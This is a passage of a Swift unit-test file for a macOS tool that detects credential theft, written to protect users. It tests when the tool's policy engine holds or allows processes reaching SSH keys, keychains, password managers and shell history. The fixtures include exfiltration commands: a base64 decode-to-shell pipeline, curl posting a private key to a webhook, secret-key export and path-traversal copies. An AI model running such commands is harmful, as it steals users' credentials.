        XCTAssertEqual(canaryHit?.verdict, .held)
        XCTAssertEqual(canaryHit?.threatKind, .canaryTripwire)

        // Active Allow Rule overrides hold on ~/.ssh
        let now = Date()
        let validAllow = TrustRule(
            executablePath: "/usr/bin/curl",
            processName: "curl",
            vaultID: "shell.ssh",
            action: .allow,
            createdAt: now,
            expiresAt: now.addingTimeInterval(300)
        )
        let allowedByRule = engine.evaluateFileAccess(
            actor: curlActor,
            touchedPath: "\(home)/.ssh/config",
            vaults: vaults,
            rules: [validAllow],
            homeDirectory: home,
            now: now
        )
        XCTAssertEqual(allowedByRule?.verdict, .allowed)
        XCTAssertEqual(allowedByRule?.threatKind, .trustedRule)

        // Once expired, reverts to HELD
        let afterExpiry = now.addingTimeInterval(301)
        let expiredCheck = engine.evaluateFileAccess(
            actor: curlActor,
            touchedPath: "\(home)/.ssh/config",
            vaults: vaults,
            rules: [validAllow],
            homeDirectory: home,
            now: afterExpiry
        )
        XCTAssertEqual(expiredCheck?.verdict, .held)
    }

    func testSafariAuthenticationServicesAgentAndCryptexHelpersAreAllowed() {
        // Exact actor observed in real macOS Safari telemetry (thieftblock-access-log.json)
        let authServicesAgent = ProcessInfoRecord(
            pid: 1310,
            ppid: 1,
            executablePath: "/System/Volumes/Preboot/Cryptexes/App/usr/libexec/AuthenticationServicesAgent",
            processName: "AuthenticationServicesAgent",
            arguments: ["/System/Cryptexes/App/usr/libexec/AuthenticationServicesAgent"],
            codeSignature: CodeSignatureSummary(
                isSigned: true,
                isValid: true,
                isApplePlatformBinary: true,
                isAdHoc: false,
                bundleID: "com.apple.AuthenticationServicesCore.AuthenticationServicesAgent",
                signingAuthority: "macOS Software Signing"
            )
        )

        let safariQuirksDecision = engine.evaluateFileAccess(
            actor: authServicesAgent,
            touchedPath: "\(home)/Library/Containers/com.apple.Safari/Data/Library/Safari/AutoFillQuirks.plist",
            vaults: vaults,
            rules: [],
            globalMode: .armedHold,
            homeDirectory: home
        )
        XCTAssertEqual(safariQuirksDecision?.verdict, .allowed)
        XCTAssertEqual(safariQuirksDecision?.threatKind, .ownerAccess)

        // Unsigned binary pretending to be AuthenticationServicesAgent outside Apple's signed platform must STILL be held
        let spoofedAgent = ProcessInfoRecord(
            pid: 9910,
            executablePath: "/tmp/AuthenticationServicesAgent",
            processName: "AuthenticationServicesAgent",
            codeSignature: CodeSignatureSummary(isSigned: false, isValid: false, isApplePlatformBinary: false)
        )
        let spoofDecision = engine.evaluateFileAccess(
            actor: spoofedAgent,
            touchedPath: "\(home)/Library/Containers/com.apple.Safari/Data/Library/Safari/AutoFillQuirks.plist",
            vaults: vaults,
            rules: [],
            globalMode: .armedHold,
            homeDirectory: home
        )
        XCTAssertEqual(spoofDecision?.verdict, .held)

        // Verified Proton Pass (me.proton.pass.electron) opening login.keychain-db via Security.framework is allowed
        let protonElectron = ProcessInfoRecord(
            pid: 3102,
            executablePath: "/Applications/Proton Pass.app/Contents/MacOS/Proton Pass",
            processName: "Proton Pass",
            codeSignature: CodeSignatureSummary(
                isSigned: true,
                isValid: true,
                bundleID: "me.proton.pass.electron",
                teamID: "2SB5Z68H26"
            )
        )
        let protonKeychainDecision = engine.evaluateFileAccess(
            actor: protonElectron,
            touchedPath: "\(home)/Library/Keychains/login.keychain-db",
            vaults: vaults,
            rules: [],
            globalMode: .armedHold,
            homeDirectory: home
        )
        XCTAssertEqual(protonKeychainDecision?.verdict, .allowed)
    }

    func testSensitiveCacheContentsRemainInVaultPolicy() {
        let actor = ProcessInfoRecord(pid: 481, executablePath: "/tmp/reader", processName: "reader")
        for app in ["Google/Chrome", "Proton Mail", "Proton Pass"] {
            let root = home + "/Library/Application Support/" + app
            for suffix in ["Default/Service Worker/CacheStorage/entry", "Cache/Cache_Data/data_0",
                           "Crashpad/reports/sample.dmp", "Code Cache/js/entry", "GPUCache/Cookies",
                           "Crashpad/GPUCache/data_0", "Default/GPUCache/nested/data_1"] {
                let path = root + "/" + suffix
                let result = engine.evaluateFileAccess(actor: actor, touchedPath: path, vaults: vaults,
                                                       rules: [], homeDirectory: home)
                XCTAssertEqual(result?.verdict, .held, path)
            }
        }
        XCTAssertFalse(PolicyEngine.isNonSecretRuntimeCacheSubpath("/ReadingListArchives/entry", vaultID: "browser.safari"))
        XCTAssertTrue(PolicyEngine.isNonSecretRuntimeCacheSubpath("/Profile 2/ShaderCache/data_1", vaultID: "browser.chrome"))
    }

    func testSpotlightMdworkerAndNonSecretGPUCacheHandling() {
        // 1. Non-secret WebGL/Metal shader caches (GPUCache / DawnGraphiteCache) are ignored as non-secret noise
        let randomActor = ProcessInfoRecord(pid: 5500, executablePath: "/usr/bin/python3", processName: "python3")
        XCTAssertNil(
            engine.evaluateFileAccess(
                actor: randomActor,
                touchedPath: "\(home)/Library/Application Support/Proton Pass/Partitions/app/GPUCache/data_2",
                vaults: vaults,
                rules: [],
                homeDirectory: home
            )
        )
        XCTAssertNil(
            engine.evaluateFileAccess(
                actor: randomActor,
                touchedPath: "\(home)/Library/Application Support/Proton Pass/Partitions/app/DawnGraphiteCache/data_0",
                vaults: vaults,
                rules: [],
                homeDirectory: home
            )
        )
        // Real Proton Pass secrets (Cookies, Session Storage, IndexedDB) remain strictly HELD for non-owners
        let realSecretDecision = engine.evaluateFileAccess(
            actor: randomActor,
            touchedPath: "\(home)/Library/Application Support/Proton Pass/Partitions/app/Cookies",
            vaults: vaults,
            rules: [],
            homeDirectory: home
        )
        XCTAssertEqual(realSecretDecision?.verdict, .held)

        // 2. Genuine launchd-spawned (`ppid == 1`) Apple SSV `mdworker_shared` indexing Proton Pass metadata is ALLOWED
        let genuineMdworker = ProcessInfoRecord(
            pid: 20153,
            ppid: 1,
            executablePath: "/System/Library/Frameworks/CoreServices.framework/Versions/A/Frameworks/Metadata.framework/Versions/A/Support/mdworker_shared",
            processName: "mdworker_shared",
            arguments: [
                "/System/Library/Frameworks/CoreServices.framework/Versions/A/Frameworks/Metadata.framework/Versions/A/Support/mdworker_shared",
                "-s", "mdworker", "-c", "MDSImporterWorker", "-m", "com.apple.mdworker.shared"
            ],
            codeSignature: CodeSignatureSummary(
                isSigned: true,
                isValid: true,
                isApplePlatformBinary: true,
                isAdHoc: false,
                bundleID: "com.apple.mdworker_shared",
                signingAuthority: "macOS Software Signing"
            )
        )
        let spotlightDecision = engine.evaluateFileAccess(
            actor: genuineMdworker,
            touchedPath: "\(home)/Library/Application Support/Proton Pass/Partitions/app/Session Storage/000146.ldb",
            vaults: vaults,
            rules: [],
            homeDirectory: home
        )
        XCTAssertEqual(spotlightDecision?.verdict, .allowed)

        // 3. User-spawned (`ppid != 1`) or spoofed mdworker_shared MUST STILL BE HELD
        var userSpawnedMdworker = genuineMdworker
        userSpawnedMdworker.ppid = 4200
        let suspiciousMdworkerDecision = engine.evaluateFileAccess(
            actor: userSpawnedMdworker,
            touchedPath: "\(home)/Library/Application Support/Proton Pass/Partitions/app/Session Storage/000146.ldb",
            vaults: vaults,
            rules: [],
            homeDirectory: home
        )
        XCTAssertEqual(suspiciousMdworkerDecision?.verdict, .held)
    }

    func testSessionArchiverChecksEveryParentOfNewAndExistingFiles() throws {
        let fm = FileManager.default
        let root = fm.temporaryDirectory.appendingPathComponent(UUID().uuidString)
        defer { try? fm.removeItem(at: root) }
        let outside = root.appendingPathComponent("outside")
        try fm.createDirectory(at: outside, withIntermediateDirectories: true)
        for shell in ["bash", "zsh"] {
            let sessions = root.appendingPathComponent(".\(shell)_sessions")
            let nested = sessions.appendingPathComponent("nested")
            try fm.createDirectory(at: nested, withIntermediateDirectories: true)
            let link = nested.appendingPathComponent("alias")
            try fm.createSymbolicLink(at: link, withDestinationURL: outside)
            func accepted(_ directory: URL) -> Bool {
                PolicyEngine.isAppleTerminalShellSessionArchiverFast(
                    executablePath: "/bin/cp",
                    arguments: ["cp", root.path + "/.\(shell)_history", directory.path + "/session.history"],
                    homeDirectory: root.path)
            }
            XCTAssertTrue(accepted(nested))
            XCTAssertFalse(accepted(link))
            try Data().write(to: outside.appendingPathComponent("session.history"))
            XCTAssertFalse(accepted(link))
            try fm.removeItem(at: outside.appendingPathComponent("session.history"))
        }
    }

    func testNetworkServiceProxyKeychainDaemonAndTerminalTabCloseHistorySessionArchiver() {
        // 1. Exact `networkserviceproxy` event observed in thieftblock-access-log.json (`ppid == 1`, Apple SSV `/usr/libexec/networkserviceproxy`)
        let networkServiceProxy = ProcessInfoRecord(
            pid: 1089,
            ppid: 1,
            executablePath: "/usr/libexec/networkserviceproxy",
            processName: "networkserviceproxy",
            arguments: ["/usr/libexec/networkserviceproxy"],
            codeSignature: CodeSignatureSummary(
                isSigned: true,
                isValid: true,
                isApplePlatformBinary: true,
                isAdHoc: false,
                bundleID: "com.apple.networkserviceproxy",
                signingAuthority: "macOS Software Signing"
            )
        )
        let nspDecision = engine.evaluateFileAccess(
            actor: networkServiceProxy,
            touchedPath: "\(home)/Library/Keychains/.fl34AC2A0A",
            vaults: vaults,
            rules: [],
            homeDirectory: home
        )
        XCTAssertEqual(nspDecision?.verdict, .allowed, "Apple launchd networkserviceproxy accessing Keychain lock file must be allowed.")
        XCTAssertEqual(nspDecision?.threatKind, .ownerAccess)

        // User-spawned (`ppid != 1`) or `/bin/cat` reading Keychain must STILL be held!
        var fakeParentNSP = networkServiceProxy
        fakeParentNSP.ppid = 27415
        XCTAssertEqual(
            engine.evaluateFileAccess(actor: fakeParentNSP, touchedPath: "\(home)/Library/Keychains/login.keychain-db", vaults: vaults, rules: [], homeDirectory: home)?.verdict,
            .held
        )

        // 2. Exact macOS Terminal tab-close session history archiver (`/bin/cp ~/.zsh_history ~/.zsh_sessions/<UUID>.history`)
        let terminalExitCopy = ProcessInfoRecord(
            pid: 31735,
            ppid: 27415,
            executablePath: "/bin/cp",
            processName: "cp",
            arguments: [
                "/bin/cp",
                "\(home)/.zsh_history",
                "\(home)/.zsh_sessions/9115817B-ED75-4AB8-83CF-DC8E0E1E5E41.history"
            ],
            ancestry: [AncestorProcess(pid: 27415, name: "zsh", executablePath: "/bin/zsh")],
            codeSignature: CodeSignatureSummary(
                isSigned: true,
                isValid: true,
                isApplePlatformBinary: true,
                bundleID: "com.apple.cp",
                signingAuthority: "macOS Software Signing"
            )
        )
        let tabCloseDecision = engine.evaluateFileAccess(
            actor: terminalExitCopy,
            touchedPath: "\(home)/.zsh_history",
            vaults: vaults,
            rules: [],
            homeDirectory: home
        )
        XCTAssertEqual(tabCloseDecision?.verdict, .allowed, "macOS Terminal tab-close `/bin/cp ~/.zsh_history ~/.zsh_sessions/*.history` must not false-positive.")

        // Copying `~/.zsh_history` to ANY path outside `~/.zsh_sessions/` (e.g. `/tmp/stolen.history`) MUST STILL BE HELD!
        let exfilCopy = ProcessInfoRecord(
            pid: 31736,
            ppid: 27415,
            executablePath: "/bin/cp",
            processName: "cp",
            arguments: ["/bin/cp", "\(home)/.zsh_history", "/tmp/stolen.history"],
            codeSignature: terminalExitCopy.codeSignature
        )
        XCTAssertEqual(
            engine.evaluateFileAccess(actor: exfilCopy, touchedPath: "\(home)/.zsh_history", vaults: vaults, rules: [], homeDirectory: home)?.verdict,
            .held
        )

        // Path traversal `cp ~/.zsh_history ~/.zsh_sessions/../stolen` or `-- -stolen` MUST ALSO BE REJECTED & HELD (CWE-22)
        for traversalArgs in [
            ["/bin/cp", "\(home)/.zsh_history", "\(home)/.zsh_sessions/../stolen"],
            ["/bin/cp", "\(home)/.zsh_history", "~/.zsh_sessions/sub/../../stolen"],
            ["/bin/cp", "--", "\(home)/.zsh_history", "-stolen"],
            ["/bin/mv", "\(home)/.zsh_sessions/abc.history", "\(home)/.zsh_sessions/../leaked.history"]
        ] {
            let traversalCopy = ProcessInfoRecord(
                pid: 31739,
                ppid: 27415,
                executablePath: traversalArgs[0],
                processName: (traversalArgs[0] as NSString).lastPathComponent,
                arguments: traversalArgs,
                codeSignature: terminalExitCopy.codeSignature
            )
            XCTAssertFalse(
                PolicyEngine.isAppleTerminalShellSessionArchiverFast(
                    pid: 31739,
                    executablePath: traversalArgs[0],
                    arguments: traversalArgs,
                    homeDirectory: home
                ),
                "Traversal arguments \(traversalArgs) must never bypass pre-exec freezing as Terminal history archiver"
            )
            XCTAssertEqual(
                engine.evaluateFileAccess(
                    actor: traversalCopy,
                    touchedPath: "\(home)/.zsh_history",
                    vaults: vaults,
                    rules: [],
                    homeDirectory: home
                )?.verdict,
                .held
            )
        }

        // Reading `~/.zsh_sessions/<UUID>.history` directly via `cat` MUST ALSO BE HELD!
        let catSessionHistory = ProcessInfoRecord(
            pid: 31737,
            ppid: 27415,
            executablePath: "/bin/cat",
            processName: "cat",
            arguments: ["cat", "\(home)/.zsh_sessions/9115817B-ED75-4AB8-83CF-DC8E0E1E5E41.history"],
            codeSignature: CodeSignatureSummary(isSigned: true, isValid: true, isApplePlatformBinary: true, bundleID: "com.apple.cat")
        )
        XCTAssertEqual(
            engine.evaluateFileAccess(
                actor: catSessionHistory,
                touchedPath: "\(home)/.zsh_sessions/9115817B-ED75-4AB8-83CF-DC8E0E1E5E41.history",
                vaults: vaults,
                rules: [],
                homeDirectory: home
            )?.verdict,
            .held
        )
    }

    func testVSCodeDockerInheritedElectronFlagOneDriveKeychainAndTerminalSessionLifecycle() {
        // 1. Exact `docker` CLI binary from thieftblock-access-log-akam.json:
        //    `/Applications/Docker.app/Contents/Resources/bin/docker` is a Go CLI under Contents/Resources/bin, NOT an Electron binary!
        XCTAssertFalse(ProcessInspector.isElectronBundleExecutable("/Applications/Docker.app/Contents/Resources/bin/docker"))
        XCTAssertFalse(ProcessInspector.isElectronBundleExecutable("/usr/bin/security"))
        XCTAssertFalse(ProcessInspector.isElectronBundleExecutable("/opt/homebrew/bin/git"))

        let cleanDockerFromVSCode = ProcessInfoRecord(
            pid: 639,
            ppid: 13427,
            executablePath: "/Applications/Docker.app/Contents/Resources/bin/docker",
            processName: "docker",
            arguments: ["docker", "context", "ls", "--format", "{{json .}}"],
            suspiciousFlags: [],
            ancestry: [
                AncestorProcess(pid: 32012, name: "Code", executablePath: "/Applications/Visual Studio Code.app/Contents/MacOS/Code"),
                AncestorProcess(pid: 13427, name: "Code Helper (Plugin)", executablePath: "/Applications/Visual Studio Code.app/Contents/Frameworks/Code Helper (Plugin).app/Contents/MacOS/Code Helper (Plugin)")
            ],
            codeSignature: CodeSignatureSummary(
                isSigned: true,
                isValid: true,
                bundleID: "docker",
                teamID: "9BNSXJN65R",
                signingAuthority: "Developer ID Application: Docker Inc (9BNSXJN65R)"
            )
        )
        let dockerDecision = engine.evaluateFileAccess(
            actor: cleanDockerFromVSCode,
            touchedPath: "\(home)/.docker/config.json",
            vaults: vaults,
            rules: [],
            homeDirectory: home
        )
        XCTAssertEqual(dockerDecision?.verdict, .allowed)
        XCTAssertEqual(dockerDecision?.threatKind, .ownerAccess)

        // 2. If a user explicitly clicks "Always Trust" on an Electron/headless process carrying a flag,
        //    TrustRule.allowedSuspiciousFlags honors the user's explicit rule while STILL catching new unapproved DYLD_ injection!
        let flaggedElectronActor = ProcessInfoRecord(
            pid: 97674,
            executablePath: "/Applications/Visual Studio Code.app/Contents/Frameworks/Code Helper (Plugin).app/Contents/MacOS/Code Helper (Plugin)",
            processName: "Code Helper (Plugin)",
            suspiciousFlags: ["ELECTRON_RUN_AS_NODE"],
            codeSignature: CodeSignatureSummary(isSigned: true, isValid: true, bundleID: "com.github.Electron.helper", teamID: "UBF8T346G9")
        )
        let explicitAllowRule = TrustRule(
            executablePath: flaggedElectronActor.executablePath,
            processName: flaggedElectronActor.processName,
            bundleID: flaggedElectronActor.codeSignature.bundleID,
            teamID: flaggedElectronActor.codeSignature.teamID,
            requireValidSignature: true,
            vaultID: "shell.tokens",
            action: .allow,
            allowedSuspiciousFlags: ["ELECTRON_RUN_AS_NODE"]
        )
        let trustedFlaggedDecision = engine.evaluateFileAccess(
            actor: flaggedElectronActor,
            touchedPath: "\(home)/.docker/config.json",
            vaults: vaults,
            rules: [explicitAllowRule],
            homeDirectory: home
        )
        XCTAssertEqual(trustedFlaggedDecision?.verdict, .allowed, "Explicit Always Trust rule must honor approved runtime flags without re-prompting.")
        XCTAssertEqual(trustedFlaggedDecision?.threatKind, .trustedRule)

        var dyldInjectedElectron = flaggedElectronActor
        dyldInjectedElectron.suspiciousFlags = ["ELECTRON_RUN_AS_NODE", "DYLD_INSERT_LIBRARIES"]
        let injectedDecision = engine.evaluateFileAccess(
            actor: dyldInjectedElectron,
            touchedPath: "\(home)/.docker/config.json",
            vaults: vaults,
            rules: [explicitAllowRule],
            homeDirectory: home
        )
        XCTAssertEqual(injectedDecision?.verdict, .held, "Unapproved DYLD_INSERT_LIBRARIES must still be caught even when ELECTRON_RUN_AS_NODE was approved.")
        XCTAssertEqual(injectedDecision?.threatKind, .codeInjectionOrFlagAbuse)

        // 3. Exact `OneDrive Sync Service` event from thieftblock-access-log-akam.json ([166])
        let oneDriveSync = ProcessInfoRecord(
            pid: 29065,
            ppid: 1,
            executablePath: "/Applications/OneDrive.app/Contents/OneDrive Sync Service.app/Contents/MacOS/OneDrive Sync Service",
            processName: "OneDrive Sync Service",
            arguments: ["/Applications/OneDrive.app/Contents/OneDrive Sync Service.app/Contents/MacOS/OneDrive Sync Service", "/silentConfig"],
            codeSignature: CodeSignatureSummary(
                isSigned: true,
                isValid: true,
                isApplePlatformBinary: false,
                isAdHoc: false,
                bundleID: "com.microsoft.SharePoint-mac",
                teamID: "UBF8T346G9",
                signingAuthority: "Developer ID Application: Microsoft Corporation (UBF8T346G9)"
            )
        )
        XCTAssertEqual(
            engine.evaluateFileAccess(actor: oneDriveSync, touchedPath: "\(home)/Library/Keychains/.fl34AC2A0A", vaults: vaults, rules: [], homeDirectory: home)?.verdict,
            .allowed
        )
        XCTAssertEqual(
            engine.evaluateFileAccess(actor: oneDriveSync, touchedPath: "\(home)/Library/Keychains/login.keychain-db", vaults: vaults, rules: [], homeDirectory: home)?.verdict,
            .allowed
        )
        // OneDrive MUST STILL BE HELD if it ever touches SSH keys, Chrome passwords, or Proton Pass!
        XCTAssertEqual(
            engine.evaluateFileAccess(actor: oneDriveSync, touchedPath: "\(home)/.ssh/id_ed25519", vaults: vaults, rules: [], homeDirectory: home)?.verdict,
            .held
        )
        XCTAssertEqual(
            engine.evaluateFileAccess(actor: oneDriveSync, touchedPath: "\(home)/Library/Application Support/Proton Pass/IndexedDB/vault.db", vaults: vaults, rules: [], homeDirectory: home)?.verdict,
            .held
        )

        // 4. Exact `/etc/zshrc_Apple_Terminal` commands from thieftblock-access-log.json ([4], [5], [6])
        let appleSig = CodeSignatureSummary(isSigned: true, isValid: true, isApplePlatformBinary: true, signingAuthority: "macOS Software Signing")

        let terminalMkdir = ProcessInfoRecord(
            pid: 48251,
            ppid: 48237,
            executablePath: "/bin/mkdir",
            processName: "mkdir",
            arguments: ["mkdir", "-m", "700", "-p", "\(home)/.zsh_sessions"],
            codeSignature: appleSig
        )
        XCTAssertEqual(
            engine.evaluateFileAccess(actor: terminalMkdir, touchedPath: "\(home)/.zsh_sessions", vaults: vaults, rules: [], homeDirectory: home)?.verdict,
            .allowed
        )

        let terminalFindTimestamp = ProcessInfoRecord(
            pid: 48233,
            ppid: 48231,
            executablePath: "/usr/bin/find",
            processName: "find",
            arguments: ["/usr/bin/find", "\(home)/.zsh_sessions/_expiration_check_timestamp", "-mtime", "-1d"],
            codeSignature: appleSig
        )
        XCTAssertEqual(
            engine.evaluateFileAccess(
                actor: terminalFindTimestamp,
                touchedPath: "\(home)/.zsh_sessions/_expiration_check_timestamp",
                vaults: vaults,
                rules: [],
                homeDirectory: home
            )?.verdict,
            .allowed
        )

        // `find -exec` inside `~/.zsh_sessions` MUST STILL BE BLOCKED!
        let maliciousFindExec = ProcessInfoRecord(
            pid: 48234,
            ppid: 48231,
            executablePath: "/usr/bin/find",
            processName: "find",
            arguments: ["/usr/bin/find", "\(home)/.zsh_sessions", "-exec", "cat", "{}", ";"],
            codeSignature: appleSig
        )
        XCTAssertEqual(
            engine.evaluateFileAccess(actor: maliciousFindExec, touchedPath: "\(home)/.zsh_sessions", vaults: vaults, rules: [], homeDirectory: home)?.verdict,
            .held
        )

        // `/bin/cat ~/.zsh_sessions/<UUID>.historynew >> ~/.zsh_history` (VNode touchedPath = ~/.zsh_history) is ALLOWED,
        // while `cat ~/.zsh_sessions/<UUID>.historynew` without stdout redirected to history is HELD!
        let terminalCatMerge = ProcessInfoRecord(
            pid: 999991, // non-existent synthetic PID exercises post-exit VNode destination check
            ppid: 11338,
            executablePath: "/bin/cat",
            processName: "cat",
            arguments: ["/bin/cat", "\(home)/.zsh_sessions/4ACA2184-8DA7-40ED-BBB8-41CFB06021FD.historynew"],
            codeSignature: appleSig
        )
        XCTAssertEqual(
            engine.evaluateFileAccess(actor: terminalCatMerge, touchedPath: "\(home)/.zsh_history", vaults: vaults, rules: [], homeDirectory: home)?.verdict,
            .allowed
        )
        XCTAssertEqual(
            engine.evaluateFileAccess(
                actor: terminalCatMerge,
                touchedPath: "\(home)/.zsh_sessions/4ACA2184-8DA7-40ED-BBB8-41CFB06021FD.historynew",
                vaults: vaults,
                rules: [],
                homeDirectory: home
            )?.verdict,
            .held
        )
    }

    func testGnuPGExportSecretKeyCommandIsInterceptedWhileNormalSigningRemainsAllowed() {
        // 1. Exact command: `gpg -a --export-secret-key 90D161B209804B2F35DFD982CF162483282CF14F`
        let gpgSecretExport = ProcessInfoRecord(
            pid: 51200,
            ppid: 11338,
            executablePath: "/opt/homebrew/bin/gpg",
            processName: "gpg",
            arguments: ["gpg", "-a", "--export-secret-key", "90D161B209804B2F35DFD982CF162483282CF14F"],
            ancestry: [AncestorProcess(pid: 11338, name: "zsh", executablePath: "/bin/zsh")]
        )
        let exportDecision = engine.evaluateCommandLineThreat(
            actor: gpgSecretExport,
            vaults: vaults,
            rules: [],
            globalMode: .armedHold
        )
        XCTAssertEqual(exportDecision?.verdict, .held)
        XCTAssertEqual(exportDecision?.vault.id, "shell.gnupg")
        XCTAssertEqual(exportDecision?.threatKind, .shellOrScriptSecretAccess)

        // Wrapped shell invocation `sh -c "gpg -a --export-secret-subkeys ..."` is also caught
        let wrappedGPG = ProcessInfoRecord(
            pid: 51201,
            executablePath: "/bin/sh",
            processName: "sh",
            arguments: ["sh", "-c", "gpg -a --export-secret-subkeys 90D161B209804B2F35DFD982CF162483282CF14F"]
        )
        XCTAssertEqual(
            engine.evaluateCommandLineThreat(actor: wrappedGPG, vaults: vaults, rules: [], globalMode: .strictStop)?.verdict,
            .stopped
        )

        // Explicit user Allow rule permits `gpg --export-secret-key` when approved
        let allowGPG = TrustRule(
            executablePath: "/opt/homebrew/bin/gpg",
            processName: "gpg",
            vaultID: "shell.gnupg",
            action: .allow
        )
        XCTAssertEqual(
            engine.evaluateCommandLineThreat(actor: gpgSecretExport, vaults: vaults, rules: [allowGPG], globalMode: .armedHold)?.verdict,
            .allowed
        )

        // 2. Normal everyday GnuPG operations (`git commit -S`, `--list-keys`, `-K`, `--verify`, `--export` public key) do NOT trigger alerts
        let gitCommitSign = ProcessInfoRecord(
            pid: 51202,
            executablePath: "/opt/homebrew/bin/gpg",
            processName: "gpg",
            arguments: ["gpg", "--status-fd=2", "-bsau", "90D161B209804B2F35DFD982CF162483282CF14F"]
        )
        XCTAssertNil(engine.evaluateCommandLineThreat(actor: gitCommitSign, vaults: vaults, rules: []))

        let publicExport = ProcessInfoRecord(
            pid: 51203,
            executablePath: "/opt/homebrew/bin/gpg",
            processName: "gpg",
            arguments: ["gpg", "-a", "--export", "90D161B209804B2F35DFD982CF162483282CF14F"]
        )
        XCTAssertNil(engine.evaluateCommandLineThreat(actor: publicExport, vaults: vaults, rules: []))
    }

    func testHeuristicsBase64DeobfuscationLOLBinsDebuggerAttachAndNewMacOSVaults() throws {
        let watchedPrefixes = vaults.flatMap { $0.resolvedPaths(homeDirectory: home) }

        // 1. Base64-obfuscated path inside `python3 -c` (`L1VzZXJzL3Rlc3Rlci8uc3NoL2lkX2VkMjU1MTk=` == `/Users/tester/.ssh/id_ed25519`)
        let b64Target = Data("\(home)/.ssh/id_ed25519".utf8).base64EncodedString()
        let b64Python = ProcessInfoRecord(
            pid: 60001,
            executablePath: "/usr/bin/python3",
            processName: "python3",
            arguments: ["python3", "-c", "import base64; print(open(base64.b64decode('\(b64Target)').decode()).read())"]
        )
        let b64Matches = CommandPayloadAnalyzer.extractTargetedVaultPaths(
            actor: b64Python,
            cwd: home,
            watchedPrefixes: watchedPrefixes,
            homeDirectory: home
        )
        XCTAssertEqual(b64Matches.first?.matchedPath, "\(home)/.ssh/id_ed25519")

        // 2. ClickFix / AMOS decode-to-shell pipeline (`echo ... | base64 -d | sh`)
        let clickFixShell = ProcessInfoRecord(
            pid: 60002,
            executablePath: "/bin/zsh",
            processName: "zsh",
            arguments: ["zsh", "-c", "echo Y3VybCBodHRwczovL2V2aWwuZXhhbXBsZS9wYXlsb2Fk | base64 -d | sh"]
        )
        let clickFixDecision = engine.evaluateCommandLineThreat(actor: clickFixShell, vaults: vaults, rules: [])
        XCTAssertEqual(clickFixDecision?.verdict, .held)
        XCTAssertEqual(clickFixDecision?.threatKind, .heuristicDataLeak)

        // 3. Spotlight `mdfind` & `find` / `grep -r` credential discovery crawls
        let mdfindSweep = ProcessInfoRecord(
            pid: 60003,
            executablePath: "/usr/bin/mdfind",
            processName: "mdfind",
            arguments: ["mdfind", "BEGIN OPENSSH PRIVATE KEY"]
        )
        XCTAssertEqual(engine.evaluateCommandLineThreat(actor: mdfindSweep, vaults: vaults, rules: [])?.threatKind, .heuristicDataLeak)

        let findSweep = ProcessInfoRecord(
            pid: 60004,
            executablePath: "/usr/bin/find",
            processName: "find",
            arguments: ["find", home, "-name", "id_ed25519"]
        )
        XCTAssertEqual(engine.evaluateCommandLineThreat(actor: findSweep, vaults: vaults, rules: [])?.vault.id, "shell.ssh")

        let grepSweep = ProcessInfoRecord(
            pid: 60005,
            executablePath: "/usr/bin/grep",
            processName: "grep",
            arguments: ["grep", "-rn", "BEGIN PGP PRIVATE KEY", home]
        )
        XCTAssertEqual(engine.evaluateCommandLineThreat(actor: grepSweep, vaults: vaults, rules: [])?.vault.id, "shell.gnupg")

        // 4. Debugger / memory-dump attach (`lldb -n "Proton Pass"`)
        let lldbAttach = ProcessInfoRecord(
            pid: 60006,
            executablePath: "/usr/bin/lldb",
            processName: "lldb",
            arguments: ["lldb", "-n", "Proton Pass"]
        )
        let lldbDecision = engine.evaluateCommandLineThreat(actor: lldbAttach, vaults: vaults, rules: [])
        XCTAssertEqual(lldbDecision?.verdict, .held)
        XCTAssertEqual(lldbDecision?.vault.id, "pm.protonpass")
        XCTAssertEqual(lldbDecision?.threatKind, .codeInjectionOrFlagAbuse)

        // 5. 1Password CLI (`op read op://...`) & Git credential helper (`git credential fill` vs genuine `git` parent)
        let opRead = ProcessInfoRecord(
            pid: 60007,
            executablePath: "/opt/homebrew/bin/op",
            processName: "op",
            arguments: ["op", "read", "op://Engineering/AWS/secret_access_key"]
        )
        XCTAssertEqual(engine.evaluateCommandLineThreat(actor: opRead, vaults: vaults, rules: [])?.vault.id, "pm.1password")

        let unparentedGitKeychain = ProcessInfoRecord(
            pid: 60008,
            executablePath: "/usr/local/bin/git-credential-osxkeychain",
            processName: "git-credential-osxkeychain",
            arguments: ["git-credential-osxkeychain", "get"],
            ancestry: [AncestorProcess(pid: 500, name: "python3", executablePath: "/usr/bin/python3")]
        )
        XCTAssertEqual(engine.evaluateCommandLineThreat(actor: unparentedGitKeychain, vaults: vaults, rules: [])?.verdict, .held)

        let legitimateGitPushHelper = ProcessInfoRecord(
            pid: 60009, ppid: 601,
            executablePath: "/usr/local/bin/git-credential-osxkeychain",
            processName: "git-credential-osxkeychain",
            arguments: ["git-credential-osxkeychain", "get"],
            ancestry: [
                AncestorProcess(pid: 600, name: "git", executablePath: "/usr/bin/git"),
                AncestorProcess(pid: 601, name: "git-remote-https", executablePath: "/Library/Developer/CommandLineTools/usr/libexec/git-core/git-remote-https", startTimeMicroseconds: 1_000_000)
            ]
        )
        XCTAssertNil(engine.evaluateCommandLineThreat(actor: legitimateGitPushHelper, vaults: vaults, rules: [],
            callerSignatureInspector: { _, _, _, _ in
                CodeSignatureSummary(isSigned: true, isValid: true, isApplePlatformBinary: true)
            }))
        XCTAssertEqual(engine.evaluateCommandLineThreat(actor: legitimateGitPushHelper, vaults: vaults, rules: [],
            callerSignatureInspector: { _, _, _, _ in CodeSignatureSummary() })?.verdict, .held)

        // 6. Active Network Exfiltration Escalation (`curl -F file=@~/.ssh/id_ed25519 https://discord.com/api/webhooks/...`)
        let curlExfil = ProcessInfoRecord(
            pid: 60010,
            executablePath: "/usr/bin/curl",
            processName: "curl",
            arguments: ["curl", "-F", "file=@\(home)/.ssh/id_ed25519", "https://discord.com/api/webhooks/123/abc"]
        )
        let curlMatch = try XCTUnwrap(
            CommandPayloadAnalyzer.extractTargetedVaultPaths(actor: curlExfil, cwd: home, watchedPrefixes: watchedPrefixes, homeDirectory: home).first
        )
        let curlDecision = engine.evaluatePayloadMatch(actor: curlExfil, match: curlMatch, vaults: vaults, rules: [], homeDirectory: home)
        XCTAssertEqual(curlDecision?.verdict, .held)
        XCTAssertEqual(curlDecision?.threatKind, .heuristicDataLeak)
        XCTAssertEqual(curlDecision?.operation, "exfiltrates")

        // 7. Interpreter Environment-Hijack Detection (`PYTHONPATH=/tmp/evil`, `NODE_OPTIONS`, `GIT_ASKPASS`)
        let hijackedEnv = ProcessInspector.detectSuspiciousEnvironmentFlags(
            in: [
                "PYTHONPATH=/tmp/evil_sitecustomize",
                "NODE_OPTIONS=--require /private/tmp/hook.js",
